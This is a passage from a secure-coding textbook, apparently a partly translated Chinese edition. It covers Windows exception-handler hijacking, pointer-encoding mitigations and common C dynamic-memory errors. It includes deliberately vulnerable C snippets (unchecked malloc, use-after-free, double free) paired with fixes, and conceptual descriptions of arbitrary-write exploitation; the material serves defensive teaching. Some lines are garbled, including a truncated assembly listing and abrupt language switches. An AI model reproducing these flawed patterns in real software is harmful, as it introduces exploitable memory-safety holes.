3 handler dd ?
4 _EXCEPTION_REGISTRATION ends
```

在此结构中，`prev` 是指向链中前一个 `EXCEPTION_HANDLER` 结构的指针，而 `handler` 是指向实际异常处理程序函数的指针。

Windows 对异常处理程序强制执行多条规则，以确保异常处理程序链和系统的完整性：

- 1. `EXCEPTION_REGISTRATION` 结构必须位于堆栈上。
- 2. 前一个 `EXCEPTION_REGISTRATION` 结构必须位于更高的堆栈地址处。
- 3. `EXCEPTION_REGISTRATION` 结构必须按双字边界对齐。
- 4. 如果可执行映像标头列出了 `SAFE_SEH` 处理程序地址，则处理程序地址必须列为 `SAFE_SEH` 处理程序。如果可执行映像标头未列出 `SAFE_SEH` 处理程序地址，则可以调用任何结构化异常处理程序。
- 5. Microsoft Visual Studio .NET 编译器支持构建带有 SAFE SEH 支持的代码，但此检查仅在 Windows XP Service Pack 2 中强制执行。

编译器在函数序言中初始化堆栈帧。Visual C++ 的典型函数序言如示例 3.18 所示。此代码建立表 3.1 中所示的堆栈帧。编译器在堆栈上为局部变量预留空间。由于局部变量紧随异常处理程序地址之后，因此异常处理程序地址可能会被堆栈变量中缓冲区溢出导致的任意值覆盖。

### 示例 3.18. 堆栈帧初始化

```
1 push ebp
2 mov ebp, esp
3 and esp, 0FFFFFFF8h
4 push 0FFFFFFFh
5 push [Exception_Handler]
6 push dword ptr fs:[00000000h]
7 mov eax, dword ptr fs:[0], esp
8 mov
```

| 堆栈偏移 | 描述 | 值 |
|---|---|---|
| -0x10 | 处理程序 | [Exception_Handler] |
| -0x0C | 前一个处理程序 | 函数启动时的 fs:[0] |
| -8 | 保护值 | -1 |
| -4 | 已保存的 ebp | ebp |
| 0 | 返回地址 | 返回地址 |

除了覆盖单个函数指针外，还可以替换线程环境块 (TEB) 中的指针以及对已注册异常处理程序列表的引用。攻击者需要将列表项作为有效载荷的一部分进行模拟，并使用任意内存写入修改第一个异常处理程序字段。虽然 Windows 的最新版本已为列表项添加了有效性检查，但 Litchfield 已在许多此类案例中演示了成功的漏洞利用 [Litchfield 2003a]。

## 系统默认异常处理

Windows 为整个进程提供全局异常过滤器和处理程序，如果之前的异常处理程序都无法处理异常，则会调用它。许多程序员为整个进程实现未处理异常过滤器，以优雅地处理意外错误条件并用于调试。

使用 SetUnhandledExceptionFilter() 函数分配未处理异常过滤器函数。此函数作为进程的最后一级异常处理程序被调用。但是，如果攻击者通过任意内存写入覆盖特定内存地址，则未处理异常过滤器可能会被重定向以运行任意代码。但是，Windows XP Service Pack 2 对指针地址进行编码，这使得此操作并非易事。在实际情况下，如果没有关于进程的详细信息，攻击者很难正确编码指针值。

### 3.11. 缓解策略

防止指针欺骗的最佳方法是消除允许内存被不当覆盖的漏洞。指针欺骗可能是由于覆盖对象指针（如本章所示）、管理动态内存时的常见错误（第 4 章）以及格式字符串漏洞（第 6 章）而引起的。消除这些漏洞来源是消除指针欺骗的最佳方法。还有其他缓解策略可以提供帮助，但不能依赖它们来解决问题。

### 堆栈金丝雀

在第 2 章中，我们研究了缓解因字符串操作缺陷和堆栈粉碎攻击而导致的漏洞的策略，包括堆栈金丝雀。不幸的是，金丝雀仅针对溢出堆栈上缓冲区并试图覆盖堆栈指针或其他受保护区域的漏洞利用有用。金丝雀不能防止修改变量、对象指针或函数指针的漏洞利用。金丝雀不能防止任何位置（包括堆栈段）发生缓冲区溢出。

### W^X

限制某些目标暴露风险的一种方法是降低易受攻击进程的特权。第 2 章中描述的 W^X 策略允许内存段可写或可执行，但不能两者兼具。此策略无法防止覆盖诸如 atexit() 所需的目标，这些目标在运行时既需要可写又需要可执行。此外，此策略并未广泛实现。

## 对函数指针进行编码和解码

程序不存储函数指针，而是可以存储指针的加密版本。攻击者需要破解加密才能将指针重定向到其他代码。类似的方法也建议用于处理敏感或个人数据，例如加密密钥或信用卡号码。

Thomas Plum 和 Arjun Bijanki [Plum 2008] 在 2008 年 9 月圣克拉拉的 WG14 会议上提议将 encode_pointer() 和 decode_pointer() 添加到 C11 标准中。这些函数在目的上相似，但在细节上略有不同，类似于 Microsoft Windows 中的两个函数（EncodePointer() 和 DecodePointer()），它们被 Visual C++ 的 C 运行时库使用。

提议的 encode_pointer() 函数具有以下规范：

### 概要

点击此处查看代码图像

```
#include <stdlib.h>
void (*) ( encode_pointer(void(*pf) ));
```

### 描述

encode_pointer() 函数对 pf 参数执行转换，使 decode_pointer() 函数能够逆转该转换。

### 返回值

转换的结果。

提议的 decode_pointer() 函数具有以下规范：

### 概要

点击此处查看代码图像

```
#include <stdlib.h>
void (*) ( decode_pointer(void(*epf) ));
```

### 描述

decode_pointer() 函数逆转由 encode_pointer() 函数执行的转换。

### 返回值

逆转换的结果。

定义这两个函数，使得用于以下表达式的任何函数指针 pfn：

```
decode_pointer(encode_pointer((void(*)())pfn));
```

然后转换为 pfn 的类型等于 pfn。

但是，如果 encode_pointer() 和 decode_pointer() 的调用在某些实现定义的条件下进行，则 encode_pointer 和 decode_pointer() 之间的这种逆向关系无效。例如，如果调用在不同的执行进程中进行，则逆向关系无效。在那种实现中，转换方法可以在编码/解码算法中对进程编号进行编码。

指针编码过程不能防止缓冲区溢出或任意内存写入，但它确实使此类漏洞更难以利用。此外，向 WG14 提出的提案被拒绝，因为人们认为指针加密和解密最好由编译器而非库来执行。因此，指针加密和解密被留作“实现质量”问题。

CERT 目前不知道有任何编译器执行函数指针加密和解密，即使作为选项也是如此。为 Microsoft Windows 开发代码的程序员应使用 EncodePointer() 和 DecodePointer() 来加密函数指针。Microsoft 在其系统代码中使用这些函数来防止任意内存写入，但要使其有效，应用程序中的所有指针（包括函数指针）都必须受到保护。对于其他平台，必须先开发该功能。

### 3.12. 总结

缓冲区溢出可以用于覆盖函数或对象指针，其方式与堆栈粉碎攻击用于覆盖返回地址的方式相同。覆盖函数或对象指针的能力取决于缓冲区溢出与目标指针的接近程度，但机会目标通常存在于同一内存段中。

破坏函数指针允许攻击者直接将控制权转移到攻击者提供的任意代码。该能力



修改对象指针并赋值会创建任意内存写入。

无论环境如何，只要存在任意内存写入，就有许多机会将控制权转移到任意代码。这些目标中的一些是C标准特性的结果（例如，`longjmp()`、`atexit()`），另一些则特定于特定编译器（例如，`.dtors` 节）或操作系统（例如，`on_exit()`）。除了本章描述的目标之外，还有许多其他目标（已知和未知）。

任意内存写入可以轻易击败基于金丝雀的保护方案。由于目标数量众多，并且需要在运行时修改其中许多目标（例如，函数指针），因此对目标进行写保护很困难。一种缓解策略是仅存储指针的加密版本。

任何内存段中发生的缓冲区溢出都可以被利用来执行任意代码，因此将变量从栈移动到数据段或堆并不是解决方案。防止由缓冲区溢出导致的指针欺骗的最佳方法是消除可能的缓冲区溢出条件。

下一章将探讨基于堆的漏洞和利用，这些漏洞和利用允许攻击者在任意位置覆盖地址。这些利用源于堆中的缓冲区溢出、向已释放内存写入以及双重释放漏洞。

### 3.13. 进一步阅读

指针欺骗攻击主要是作为对StackGuard等产品中引入栈金丝雀检查的响应而开发的。Rafal Wojtczuk讨论了覆盖GOT条目以击败Solar Designer的不可执行栈补丁[Wojtczuk 1998]。Matt Conover 1999年关于堆利用的论文包含几个指针欺骗攻击示例[Conover 1999]。Bulba和Gerardo Richarte也描述了用于击败StackShield和StackGuard保护方案的指针欺骗利用[Bulba 2000, Richarte 2002]。David Litchfield讨论了异常处理程序劫持[Litchfield 2003a, 2003b]。rix在*Phrack* 56中描述了"Smashing C++ VPTRs"[rix 2000]。J. Pincus对指针欺骗攻击提供了很好的概述[Pincus 2004]。

## 第 4 章 动态内存管理

与Fred Long、Gerhard Muenz和Martin Sebor¹合著

- Fred Long是英国阿伯里stwyth大学计算机科学系的高级讲师。Gerhard Muenz是西门子AG公司技术部的讲师和研究人员。Martin Sebor是思科系统公司的技术领导。

> _拇指刺痛，邪恶之物此路而来。开门吧，锁，无论是谁敲门！_
> —威廉·莎士比亚，《麦克白》，第4幕，第1场

处理可变数量数据元素的C和C++程序需要使用动态内存来管理这些数据。绝大多数非安全关键型应用程序都使用动态存储分配。

内存管理长期以来一直是难以捉摸的编程缺陷、安全缺陷和漏洞的根源。

例如，两次释放内存的编程缺陷可能导致可利用的漏洞。缓冲区溢出不仅在覆盖栈内存时危险，而且在发生在堆中时也可以被利用。

本章描述了Linux和Windows平台上C和C++的动态内存管理，调查了常见的动态内存管理错误，并评估了相应的安全风险。

堆中的内存由动态内存分配器（或称为_内存管理器_）管理。Doug Lea的malloc和Microsoft的RtlHeap²被用作内存管理器的示例，这些内存管理器在使用不当时容易受到攻击。选择这两个内存管理器是因为它们被广泛采用。它们绝非唯一容易受到基于堆的利用的动态内存管理器。尽管这些内存管理器被利用的具体细节各不相同，但所有这些漏洞都源于一小组因编码错误而引入程序中的未定义行为。

- RTLheap中的RTL代表运行时库。

### 4.1. C内存管理

### C标准内存管理函数

以下内存管理函数由C标准指定，并在多个平台的现有编译器实现中广泛可用。包括Microsoft Windows变体在内的一些操作系统提供了额外的、特定于平台的API。C标准定义了四个内存分配函数：

`malloc(size_t size)` 分配 `size` 字节并返回指向分配内存的指针。它返回指向最严格对齐对象的指针，该对象可以放置在分配的存储中。分配的内存未初始化为已知值。

`aligned_alloc(size_t alignment, size_t size)` 为对齐由 `alignment` 指定的对象分配 `size` 字节的空间。`alignment` 的值必须是实现支持的有效对齐值，且 `size` 的值必须是 `alignment` 的整数倍，否则行为未定义。`aligned_alloc()` 函数返回指向分配空间的指针，如果分配失败则返回空指针。

`realloc(void *p, size_t size)` 将由 `p` 指向的内存块大小更改为 `size` 字节。内容在旧大小和新大小的最小值范围内保持不变；新分配的内存未初始化，因此具有不确定的值。如果内存请求无法成功，则旧对象保持完整且没有值被更改。如果 `p` 是空指针，则该调用等效于 `malloc(size)`。如果 `size` 等于 0，则该调用等效于 `free(p)`，但应避免使用这种释放内存的惯用法。除非 `p` 是空指针，否则它必须是之前对 `malloc()`、`calloc()`、`aligned_alloc()` 或 `realloc()` 调用返回的。

`calloc(size_t nmemb, size_t size)` 为由 `nmemb` 个元素组成的数组分配内存，每个元素 `size` 字节，并返回指向分配内存的指针。内存被设置为 0。

内存分配函数返回指向分配内存的指针，该指针适用于任何对象类型的对齐，如果请求失败则返回空指针。通过连续调用内存分配函数分配的存储的顺序和连续性未指定。分配对象的生存期从分配开始直到释放。每次这样的分配都返回指向与任何其他对象不相交的对象的指针。返回的指针指向分配空间的起始位置（最低字节地址）。如果无法分配空间，则返回空指针。

C标准还定义了一个内存释放函数：

`free(void *p)` 释放由 `p` 指向的内存空间，该空间必须是之前对 `aligned_alloc()`、`malloc()`、`calloc()` 或 `realloc()` 的调用返回的。如果引用的内存不是由这些函数之一分配的，或者 `free(p)` 之前已被调用，则会发生未定义行为。如果 `p` 是空指针，则不执行任何操作。

由C内存分配函数分配的对象具有*已分配*存储持续时间。存储持续时间是对象的属性，定义了包含该对象的存储的最小潜在生存期。这些对象的生存期不限于创建它们的作用域，因此，例如，如果在函数中调用 `malloc()`，则分配的内存在函数返回后仍然存在。

### 对齐

完整对象类型具有*对齐要求*，这些要求限制了该类型对象可以分配的地址。对齐是一个由实现定义的整数值，表示给定对象可以分配的连续地址之间的字节数。对象类型对该类型的每个对象施加对齐要求。例如，在SPARC或Intel x86等32位机器上，或在任何从68020开始的Motorola芯片上，每个对象通常都必须“自对齐”，即从其类型大小的倍数地址开始。因此，32位类型必须从32位边界开始，16位类型从16位边界开始，8位类型可以从任何地方开始，而结构体/数组/联合类型具有其最严格成员的对齐方式。

这些规则是机器原生寻址模式的结果。消除对齐要求通常会减慢内存访问速度，因为需要生成代码来执行跨字边界或从奇地址进行的字段访问，而这些访问速度较慢。

### 完整对象

对象可以包含其他对象，称为*子对象*。子对象可以是成员子对象、基类子对象或数组元素。不是任何其他对象的子对象的对象称为*完整对象*。[ISO/IEC 14882:2011]

对齐存在从弱到强或从宽松到严格的顺序。更严格的对齐具有更大的对齐值。

满足对齐要求的地址也满足任何较弱的有效对齐要求。类型 `char`、`signed char` 和 `unsigned char` 具有最弱的对齐要求。对齐表示为 `size_t` 类型的值。每个有效对齐值都是非负整数2的幂。有效对齐包括基本类型的对齐以及一组可选的其他实现定义值。

*基本对齐*小于或等于编译器在所有上下文中支持的最大对齐。`max_align_t` 类型的对齐是编译器在所有上下文中支持的最大对齐。指定 `alignas(max_align_t)` 的声明请求适用于该平台上任何类型的对齐。扩展对齐大于 `max_align_t` 类型的对齐。具有扩展对齐要求的类型也称为*超对齐*类型。每个超对齐类型是或包含一个结构体或联合类型，其中有一个成员应用了扩展对齐。如果实现支持，可以使用 `aligned_alloc()` 函数分配比正常更严格对齐的内存。如果程序请求的对齐大于 `alignof(max_align_t)`，则该程序不可移植，因为对超对齐类型的支持是可选的。

在C标准中引入 `_Alignas` 关键字和 `aligned_alloc()` 函数的主要理由是支持单指令流多数据流（SIMD）计算。在SIMD中，多个处理元素同时对多个数据执行相同的操作。流式SIMD扩展（SSE）是x86架构的SIMD指令集扩展，由Intel设计并于1999年在其Pentium III系列处理器中引入。支持Intel SSE的处理器有八个128位寄存器，每个寄存器可以包含四个单精度浮点数。SSE指令处理的每个浮点数组必须具有16字节对齐。

可以使用 `aligned_alloc()` 动态分配16字节对齐的值，如下所示：

点击此处查看代码图像

```
// allocate 16-byte aligned data
float *array = (float *)aligned_alloc(16, ARR_SIZE * sizeof(float));
```

`aligned_alloc()` 函数永远不会返回比实现在所有上下文中支持的最大对齐更弱的对齐，因此尽管以下代码看起来不正确，但它实际上工作正常：

```
1 size_t alignment = alignof(char);
2 size_t size = sizeof(int) * alignment;
3 int *p = aligned_alloc(alignment, size);
4 *p = 5;
```

在此示例中，`alignof(char) < alignof(max_align_t)`，因此使用最大基本对齐 `alignof(max_align_t)`。为了可移植性，使用 `aligned_alloc()` 的推荐方法是使用对齐参数，其值为



applying the `alignof` operator to the appropriate type.

One issue with allocating more strictly aligned memory involves reallocation. If you call the `realloc()` function on a pointer returned from `aligned_alloc()`, the C Standard does not require that the stricter-than-normal alignment be preserved. This issue is described further by *The CERT C安全编码标准* [Seacord 2008], "MEM36-C. 在调用`realloc()`函数前检查内存空间的对齐。"

## alloca() 和可变长度数组

The `alloca()` function allocates memory in the stack frame of the caller. This memory is automatically freed when the function that called `alloca()` returns. The `alloca()` function returns a pointer to the beginning of the allocated space.

The `alloca()` function is not defined in POSIX or C but can be found on a number of BSD systems, GCC, and Linux distributions. The `alloca()` function is often implemented as an inline function, often consisting of a single instruction to adjust the stack pointer. As a result, `alloca()` does not return a null error and can make allocations that exceed the bounds of the stack.

Because memory allocated by the standard C memory allocation functions must be freed, programmers often get confused and free the memory returned by `alloca()`, which must not be freed. Calling `free()` on a pointer not obtained by calling a memory allocation function is a serious error and undefined behavior. Specifically, the C Standard states that the behavior is undefined if the pointer argument to the `free()` or `realloc()` function does not match a pointer earlier returned by a memory management function or if the space has been deallocated by a call to `free()` or `realloc()`.

Although it has some advantages, the use of `alloca()` is discouraged. In particular, it should not be used with large or unbounded allocations because using this function will exhaust the memory allocated to the stack.

The C99 standard introduced a better `alloca()` function in the form of variable-length arrays (VLAs). VLAs are a conditional feature that may not be supported by your implementation. The `__STDC_NO_VLA__` macro will be defined as the integer constant 1 if your implementation does not support VLAs.

VLAs are essentially the same as traditional C arrays except that they are declared with a size that is not a constant integer expression. VLAs can be declared only at block scope or function prototype scope and no linkage. A VLA can be declared as follows:

```
int f(size_t size) {
    char vla[size];
    /* ... */
}
```

The lifetime of a VLA extends from its declaration until execution of the program leaves the scope of the declaration.

Leaving the innermost block containing the declaration or jumping to a point in that block or to an embedded block before the declaration are all examples of leaving the scope of the declaration.

Undefined behavior occurs if the size does not evaluate to a positive value. In addition, if the magnitude of the argument is excessive, the program may behave in an unexpected way, for example, by making allocations that exceed the bounds of the stack. An attacker may be able to leverage this behavior to overwrite critical program data [Griffiths 2006]. The programmer must ensure that size arguments to VLAs, especially those derived from untrusted data, are in a valid range. The size of each instance of a VLA type does not change during its lifetime. See *The CERT C安全编码标准* [Seacord 2008], "ARR32-C. 确保可变长度数组的大小参数在有效范围内," for more information.

A full declarator is a declarator that is not part of another declarator. If there is a declarator specifying a VLA type in the nested sequence of declarators in a full declarator, the type specified by the full declarator is variably modified. For example, in the following declarator:

```
int *a[n]; // variable length array of pointers to ints
```

the full declarator is `*a[n]`. The inner declarator is `a[n]`, which is variably modified, so the outer one is too. Additionally, any type derived by declarator type derivation from a variably modified type is itself variably modified.

### 4.2. 常见C内存管理错误

Dynamic memory management in C programs can be extremely complicated and consequently prone to defects. Common programming defects related to memory management include initialization errors, failing to check return values, dereferencing null or invalid pointers, referencing freed memory, freeing the same memory multiple times, memory leaks, and zero-length allocations.

indeterminate. A common error is incorrectly assuming that `malloc()` initializes this memory to all bits zero. This problem is further described by *The CERT C安全编码标准* [Seacord 2008], “MVO9-C. Do not assume memory allocation functions initialize memory.” Failure to follow this recommendation can result in violations of “EXP33-C. Do not reference uninitialized memory.”

## 示例4.1. 读取未初始化的内存

Click here to view code image

```
01 /* return y = Ax */
02 int *matvec(int **A, int *x, int n) {
03   int *y = malloc(n * sizeof(int));
04   int i, j;
05
06   for (i = 0; i < n; i++)
07     for (j = 0; j < n; j++)
08       y[i] += A[i][j] * x[j];
09
10   return y;
11 }
```

Initializing large blocks of memory can degrade performance and is not always necessary. The decision by the C standards committee to not require `malloc()` to initialize this memory reserves this decision for the programmer. If required, you can initialize memory using `memset()` or by calling `calloc()`, which zeros the memory. When calling `calloc()`, ensure that the arguments, when multiplied, do not wrap. *The CERT C安全编码标准* [Seacord 2008], “MEM07-C. Ensure that the arguments to `calloc()`, when multiplied, can be represented as a `size_t`,” further describes this problem.

Failing to initialize memory when required can also create a confidentiality or privacy risk. An example of this risk is the Sun tarball vulnerability [Graff 2003]. The tar program is used to create archival files on UNIX systems. In this case, the tar program on Solaris 2.0 systems inexplicably included fragments of the `/etc/passwd` file, an example of an information leak that could compromise system security.

The UNIX tar (tape archive) command was originally designed to copy blocks of disk storage to magnetic tape. Today, tar is the predominant method of grouping files for transfer between UNIX systems.

The problem in this case was that the `tar` utility failed to initialize the dynamically allocated memory it was using to read a block of data from the disk. Unfortunately, before allocating this block, the `tar` utility invoked a system call to look up user information from the `/etc/passwd` file. This memory chunk was deallocated by `free()` and then reallocated to the `tar` utility as the read buffer. The `free()` function is similar to `malloc()` in that neither is required to clear memory, and it would be unusual to find an implementation that did so. Sun fixed the Sun tarball vulnerability by replacing the call to `malloc()` with a call to `calloc()` in the `tar` utility. The existing solution is extremely fragile because any changes may result in the sensitive information being reallocated elsewhere in the program and leaked again, resulting in a *déjà vu* (a vulnerability that has “already been seen”).

In cases like the Sun tarball vulnerability, where sensitive information is used, it is important to clear or overwrite the sensitive information before calling `free()`, as recommended by MEM03-C of *The CERT C安全编码标准* [Seacord 2008]: “Clear sensitive information stored in reusable resources.” Clearing or overwriting memory is typically accomplished by calling the C Standard `memset()` function. Unfortunately, compiler optimizations may silently remove a call to `memset()` if the memory is not accessed following the write. To avoid this possibility, you can use the `memset_s()` function defined in Annex K of the C Standard (if available). Unlike `memset()`, the `memset_s()` function assumes that the memory being set may be accessed in the future, and consequently the function call cannot be optimized away. See *The CERT C安全编码标准* [Seacord 2008], “MSC06-C. Be aware of compiler optimization when dealing with sensitive data,” for more information.

## 未检查返回值

Memory is a limited resource and can be exhausted. Available memory is typically bounded by the sum of the amount of physical memory and the swap space allocated to the operating system by the administrator. For example, a system with 1GB of physical memory configured with 2GB of swap space may be able to allocate, at most, 3GB of heap space to all running processes (minus the size of the operating system itself and the text and data segments of all running processes). Once all virtual memory is allocated, requests for more memory will fail. AIX and Linux have (nonconforming) behavior whereby



分配请求可以针对超过此最大值的块成功，但当进程尝试访问无法由 RAM 或交换空间支持的内存时，内核会终止该进程 [Rodrigues 2009]。

堆耗尽可能由多种原因引起，包括：

- 内存泄漏（动态分配的内存在不再需要后未被释放；请参阅即将介绍的“内存泄漏”部分）
- 常见数据结构实现不正确（例如，哈希表或向量）
- 整个系统内存被耗尽，可能是因为其他进程
- 由其他进程的内存使用引起的暂时性条件

CERT C 安全编码标准 [Seacord 2008]，“MEM11-C. 不要假设堆空间无限，”警告避免内存耗尽。

内存分配函数的返回值指示分配的成功或失败。aligned_alloc()、calloc()、malloc() 和 realloc() 函数在请求的内存分配失败时返回空指针。

应用程序员必须确定何时发生错误，并以适当的方式处理错误。因此，CERT C 安全编码标准 [Seacord 2008]，“MEM32-C. 检测并处理内存分配错误，”要求检测并妥善管理这些错误。

如果请求的空间无法分配，C 内存分配函数将返回空指针。示例 4.2 展示了一个使用 malloc() 分配内存并测试返回值的函数。

### 示例 4.2. 检查 malloc() 的返回代码

点击此处查看代码图片

```
01 int *create_int_array(size_t nelements_wanted) {
02   int *iptr = (int *)malloc(sizeof(int) * nelements_wanted);
03   if (iptr != NULL) {
04     memset(iptr, 0, sizeof(int) * nelements_wanted);
05   }
06   else {
07     return NULL;
08   }
09   return iptr;
10 }
```

当无法分配内存时，制定一致的恢复计划是个好主意，即使您的解决方案是打印错误消息并以非零退出状态退出。

未能检测并正确处理内存分配错误可能导致不可预测且非预期的程序行为。例如，9.0.124.0 之前的 Adobe Flash 版本未检查 calloc() 的返回值，导致了一个漏洞 (VU#159523)。即使 calloc() 返回空指针，Flash 也会写入返回值的偏移量。解引用空指针通常会导致程序崩溃，但解引用空指针的偏移量允许利用在不崩溃程序的情况下成功。

“MEM32-C. 检测并处理内存分配错误，”收录于 CERT C 安全编码标准 [Seacord 2008]，包含此问题的另一个示例。假设在以下示例中，temp_num、tmp2 和 num_of_records 受恶意用户控制，攻击者可以通过为 num_of_records 提供大值来导致 malloc() 失败：

点击此处查看代码图片

```
1 signal_info *start = malloc(num_of_records * sizeof(signal_info));
2 signal_info *point = (signal_info *)start;
3 point = start + temp_num - 1;
4 memcpy(point->sig_desc, tmp2, strlen(tmp2));
5 /* ... */
```

当 malloc() 失败时，它返回一个被赋给 start 的空指针。temp_num 的值在加到 start 时会按 signal_info 的大小进行缩放。生成的指针值存储在 point 中。要利用此漏洞，攻击者可以提供一个 temp_num 值，使 point 引用一个可写地址，控制最终会被转移到该地址。该地址的内存被 tmp2 引用的字符串内容覆盖，导致任意代码执行漏洞。

可以通过简单地测试 malloc() 返回的指针是否不为空，并适当处理分配错误来消除此漏洞：

点击此处查看代码图片

```
01 signal_info *start = malloc(num_of_records * sizeof(signal_info));
02 if (start == NULL) {
03 /* handle allocation error */
04 }
05 else {
06 signal_info *point = (signal_info *)start;
07 point = start + temp_num - 1;
08 memcpy(point->sig_desc, tmp2, strlen(tmp2));
09 /* ... */
10 }
```

## 解引用空指针或无效指针

一元 * 运算符表示间接寻址。如果操作数不指向对象或函数，则一元 * 运算符的行为是未定义的。

通过一元 * 运算符解引用指针的无效值包括空指针、对于所指向对象类型而言对齐不当的地址，以及对象生命周期结束后的地址。

解引用空指针通常会导致段错误，但并非总是如此。例如，许多 Cray 超级计算机在地址 0 处有内存映射，因此它就像任何其他内存引用一样工作。许多嵌入式系统也是如此。其他嵌入式系统在地址 0 处有寄存器映射，因此覆盖它们可能会产生不可预测的后果。每个实现都可以自由选择最适合其环境的方案，包括性能、地址空间节约以及可能与硬件或整个实现相关的任何其他考虑因素。然而，在某些情况下，解引用空指针可能导致任意代码执行。CERT C 安全编码标准 [Seacord 2008]，“EXP34-C. 不要解引用空指针，”进一步描述了解引用空指针的问题。

一个可利用的空指针解引用的现实世界示例源于部署在流行基于 ARM 的手机上的易受攻击的 libpng 库版本 [Jack 2007]。libpng 库实现了其自己的 malloc() 包装器，在出错或传入 0 字节长度参数时返回空指针。

点击此处查看代码图片

```
png_charp chunkdata;
chunkdata = (png_charp)png_malloc(png_ptr, length + 1);
```

chunkdata 指针后来被用作 memcpy() 调用中的目标参数。直接写入内存分配函数返回的指针比使用指针作为指针运算的操作数更常见，但通常利用性较低。

如果向此示例中的代码提供长度字段 -1，则加法会回绕到 0，png_malloc() 随后返回空指针，该指针被赋给 chunkdata。随后的 memcpy() 调用会导致用户定义的数据从地址 0 开始覆盖内存。从内存地址 0 进行写入或读取通常会引用无效或未使用的内存。在 ARM 和 XScale 架构中，地址 0 映射在内存中并用作异常向量表。

同样，可以通过确保 malloc() 或其他内存分配函数或包装器返回的指针不是空指针来轻松消除此漏洞。示例中违反的 CERT C 安全编码标准 [Seacord 2008] 规则是“MEM35-C. 为对象分配足够的内存。”建议“MEM04-C. 不要执行零长度分配”也被违反。

## 引用已释放内存

除非指向该内存的所有指针都已设置为 NULL 或以其他方式被覆盖，否则可以访问已释放的内存。（不幸的是，free() 函数无法将其指针参数设置为 NULL，因为它接受单个 void * 类型参数，而不是 void **。）以下循环 [Kernighan 1988] 中可以看到这种编程错误的示例，该循环在首先释放 p 引用的内存后解引用 p：

点击此处查看代码图片

```
for (p = head; p != NULL; p = p->next)
free(p);
```

执行此操作的正确方法是在释放前保存所需的指针：

点击此处查看代码图片

```
for (p = head; p != NULL; p = q) {
  q = p->next;
  free(p);
}
```

从已释放内存读取是未定义行为，但几乎总是不会发生内存故障就能成功，因为已释放内存由内存管理器回收。但是，不能保证内存内容未被更改。虽然内存通常不会被 free() 调用擦除，但内存管理器可能会使用部分空间来管理空闲或 `unallocated` 内存。如果内存块已被重新分配，则整个内容可能已被替换。因此，这些错误可能未被检测到，因为内存内容在测试期间可能保留，但在运行期间被修改。

写入已释放的内存位置也不太可能导致内存故障，但可能导致许多严重问题。如果内存已被重新分配，程序员可能会覆盖内存，认为内存块专用于特定变量，而实际上它正在被 `shared`。在这种情况下，变量包含最后写入的任何数据。如果内存未被重新分配，写入空闲块可能会覆盖并损坏内存管理器使用的数据结构。当写入的数据由攻击者控制时，这可以（并且已经）被用作利用的基础，如本章后面详细所述。

## 多次释放内存

管理动态内存的另一个危险错误是多次释放同一内存块（最常见的场景是双重释放）。此错误很危险，因为它可能以不易立即察觉的方式损坏内存管理器中的数据结构。由于许多程序员没有意识到多次释放同一内存可能导致可利用的漏洞，因此此问题更加严重。

示例 4.3 中的示例程序两次释放了 `x` 引用的内存块：一次在第 3 行，再次在第 6 行。此示例典型地体现了复制粘贴错误，即程序员复制并粘贴了一段代码，然后更改其中某个元素（通常是变量名）。在此示例中，很容易想象程序员忽略了将第 6 行中对 `x` 的引用更改为对 `y` 的引用，从而无意中释放了两次内存（并且也泄漏了内存）。

### 示例 4.3. x 引用的内存被释放两次

![](img/306ff08bf9633cc820247ee762b7c9da_105_0.png)

```
x = malloc(n * sizeof(int));
/* access memory referenced by x */
free(x);
y = malloc(n * sizeof(int));
/* access memory referenced by y */
free(x);
```

如果省略的“访问由 x 和 y 引用的内存”语句包含许多行代码，则错误可能不那么明显。

多次释放内存的另一个常见原因是在错误处理中，当一块内存因错误处理而被释放，然后在正常处理期间再次被释放。

## 内存泄漏

当动态分配的内存在不再需要后未被释放时，就会发生内存泄漏。许多内存泄漏很明显，但有些不那么明显。例如，在启动时只分配一次内存块通常不被视为内存泄漏。但是，如果此启动代码位于动态可加载库中，该库被多次加载和卸载到进程的地址空间中（如插件所做），它可能会迅速耗尽可用内存。另一个问题是在从 `main()` 返回之前释放动态分配的内存。在大多数操作环境中，这不是必需的，这些环境在进程退出后会释放所有内存。但是，通常被认为良好的做法是确保所有已分配的内存都被释放，因为这种纪律有助于防止可利用的内存泄漏。

内存泄漏在长期运行的进程中可能很麻烦，或者在资源耗尽攻击（一种拒绝服务攻击）中被利用。如果攻击者能够识别导致内存被分配但未释放的外部操作，内存最终可能会被耗尽。一旦内存耗尽，额外的分配将失败，应用程序无法在不一定崩溃的情况下处理有效的用户请求。此技术还可用于探测双重释放漏洞和其他安全缺陷的错误恢复代码。

自动检测内存泄漏可能很困难，因为不总是清楚内存何时以及是否可能



再次引用。在示例 4.4 中，函数中的内存泄漏很明显，因为存储调用返回值的最后一个指针的生存期已结束，而没有使用该指针值调用标准内存释放函数：

### 示例 4.4. 自动检测内存泄漏

单击此处查看代码图像

```
1 int f(void) {
2     char *text_buffer = (char *)malloc(BUFSIZ);
3     if (text_buffer == NULL) {
4         return -1;
5     }
6     return 0;
7 }
```

## 零长度分配

C 标准规定：

> 如果请求的空间大小为零，行为由实现定义：要么返回空指针，要么行为就像大小为某个非零值一样，只是返回的指针不得用于访问对象。

此外，当请求 0 字节时，内存分配函数成功调用所分配的存储量是未指定的。在内存分配函数返回非空指针的情况下，对分配的内存区域进行读取或写入会导致未定义行为。通常，指针指向完全由控制结构组成的零长度内存块。覆盖这些控制结构会损坏内存使用的数据结构。

CERT C 安全编码标准 [Seacord 2008]，“MEM04-C. 不执行零长度分配”，提供了关于零长度分配的其他指导。

realloc() 函数是最有问题的内存管理函数。realloc() 函数释放旧对象并返回指向指定大小新对象的指针。但是，如果无法为新对象分配内存，它不会释放旧对象，旧对象的值保持不变。与 malloc(0) 类似，realloc(p, 0) 的行为由实现定义。

POSIX 标准 [IEEE Std 1003.1-2008] 规定：

> 成功完成且大小不等于 0 时，realloc() 将返回指向（可能已移动）分配空间的指针。如果 size 为 0，将返回空指针或可成功传递给 free() 的唯一指针。

> 如果没有足够的可用内存，realloc() 将返回空指针 [CX Option Start] 并将 errno 设置为 [ENOMEM] [CX Option End]。

由 [CX Option Start] 和 [CX Option End] 括起来的文本旨在作为 C 标准的扩展。

直到最近，在许多 Linux 系统的手册页上都出现了以下使用 realloc() 的惯用法：

单击此处查看代码图像

```
1 char *p2;
2 char *p = malloc(100);
3 ...
4 if ((p2 = realloc(p, nsize)) == NULL) {
5     free(p);
6     p = NULL;
7     return NULL;
8 }
9 p = p2;
```

